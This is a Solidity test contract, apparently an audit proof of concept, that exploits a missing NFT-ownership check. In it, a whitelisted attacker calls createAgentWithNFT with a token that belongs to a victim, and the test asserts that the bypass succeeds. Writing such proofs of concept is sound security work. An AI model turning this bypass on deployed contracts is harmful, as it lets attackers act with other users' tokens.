// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xA11CE);
        address victim = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        bytes32 pid = keccak256("victim-token-bypass");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "https://example.com",
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("createAgentWithNFT_victimToken", address(blueprint), data);
        assertTrue(ok, "bypass failed: ownership check enforced");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "agent not created");
    }
}
